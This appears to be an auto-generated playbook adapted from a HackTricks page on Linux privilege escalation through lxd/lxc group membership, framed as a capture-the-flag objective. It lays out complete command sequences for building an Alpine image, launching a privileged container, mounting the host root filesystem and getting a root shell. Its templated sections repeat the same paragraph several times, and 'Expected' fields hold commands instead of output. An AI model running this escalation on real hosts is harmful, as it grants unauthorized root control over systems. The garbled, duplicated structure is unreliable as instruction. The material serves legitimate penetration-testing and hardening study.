# lxd/lxc Group - Privilege escalation

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8E896C48B3AF8F49`
> Repository: shishirsub10/hacktricks
> Original path: linux-hardening/privilege-escalation/interesting-groups-linux-pe/lxd-privilege-escalation.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/linux-hardening/privilege-escalation/interesting-groups-linux-pe/lxd-privilege-escalation.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

You can install in your machine this distro builder: https://github.com/lxc/distrobuilder (follow the instructions of the github): Upload the files lxd.tar.xz and rootfs.squashfs, add the image to the repo and create a container: {% hint style="danger" %} If you find this error _Error: No storage pool found. Please create a new storage pool_\ Run lxd init and repeat the previous chunk of commands {% endhint %} Finally you can execute the container and get root:

## Concept

You can install in your machine this distro builder: https://github.com/lxc/distrobuilder (follow the instructions of the github): Upload the files lxd.tar.xz and rootfs.squashfs, add the image to the repo and create a container: {% hint style="danger" %} If you find this error _Error: No storage pool found. Please create a new storage pool_\ Run lxd init and repeat the previous chunk of commands {% endhint %} Finally you can execute the container and get root:

## Objective

Reproduce the documented solution for lxd/lxc Group - Privilege escalation and recover the flag.

## Prerequisites

- Install: sudo apt install -y git golang-go debootstrap rsync gpg squashfs-tools

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Method 1
- Method 1 (command 2)
- Method 2
- With internet

## Tools

wget, git

## Phases

### analysis: Method 1

You can install in your machine this distro builder: https://github.com/lxc/distrobuilder (follow the instructions of the github): Upload the files lxd.tar.xz and rootfs.squashfs, add the image to the repo and create a container: {% hint style="danger" %} If you find this error _Error: No storage pool found. Please create a new storage pool_\ Run lxd init and repeat the previous chunk of commands {% endhint %} Finally you can execute the container and get root:

```bash
sudo su
#Install requirements
sudo apt update
sudo apt install -y git golang-go debootstrap rsync gpg squashfs-tools
#Clone repo
git clone https://github.com/lxc/distrobuilder
#Make distrobuilder
cd distrobuilder
make
#Prepare the creation of alpine
mkdir -p $HOME/ContainerImages/alpine/
cd $HOME/ContainerImages/alpine/
wget https://raw.githubusercontent.com/lxc/lxc-ci/master/images/alpine.yaml
#Create the container
sudo $HOME/go/bin/distrobuilder build-lxd alpine.yaml -o image.release=3.18
```

**Expected:** lxc start privesc
lxc exec privesc /bin/sh
[email protected]:~# cd /mnt/root #Here is where the filesystem is mounted

### analysis: Method 1 (command 2)

You can install in your machine this distro builder: https://github.com/lxc/distrobuilder (follow the instructions of the github): Upload the files lxd.tar.xz and rootfs.squashfs, add the image to the repo and create a container: {% hint style="danger" %} If you find this error _Error: No storage pool found. Please create a new storage pool_\ Run lxd init and repeat the previous chunk of commands {% endhint %} Finally you can execute the container and get root:

```bash
lxc image import lxd.tar.xz rootfs.squashfs --alias alpine

# Check the image is there
lxc image list

# Create the container
lxc init alpine privesc -c security.privileged=true

# List containers
lxc list

lxc config device add privesc host-root disk source=/ path=/mnt/root recursive=true
```

**Expected:** lxc start privesc
lxc exec privesc /bin/sh
[email protected]:~# cd /mnt/root #Here is where the filesystem is mounted

### analysis: Method 2

Build an Alpine image and start it using the flag security.privileged=true, forcing the container to interact as root with the host filesystem. Alternatively https://github.com/initstring/lxd\_root

```bash
# build a simple alpine image
git clone https://github.com/saghul/lxd-alpine-builder
cd lxd-alpine-builder
sed -i 's,yaml_path="latest-stable/releases/$apk_arch/latest-releases.yaml",yaml_path="v3.8/releases/$apk_arch/latest-releases.yaml",' build-alpine
sudo ./build-alpine -a i686

# import the image
lxc image import ./alpine*.tar.gz --alias myimage # It's important doing this from YOUR HOME directory on the victim machine, or it might fail.

# before running the image, start and configure the lxd storage pool as default
lxd init

# run the image
lxc init myimage mycontainer -c security.privileged=true

# mount the /root into the image
lxc config device add mycontainer mydevice disk source=/ path=/mnt/root recursive=true

# interact with the container
lxc start mycontainer
lxc exec mycontainer /bin/sh
```

### analysis: With internet

You can follow these instructions.

**Expected:** lxc init ubuntu:16.04 test -c security.privileged=true
lxc config device add test whatever disk source=/ path=/mnt/root recursive=true 
lxc start test
lxc exec test bash
[email protected]:~# cd /mnt/root #Here is where the filesystem is mounted

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `linux-hardening/privilege-escalation/interesting-groups-linux-pe/lxd-privilege-escalation.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/linux-hardening/privilege-escalation/interesting-groups-linux-pe/lxd-privilege-escalation.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
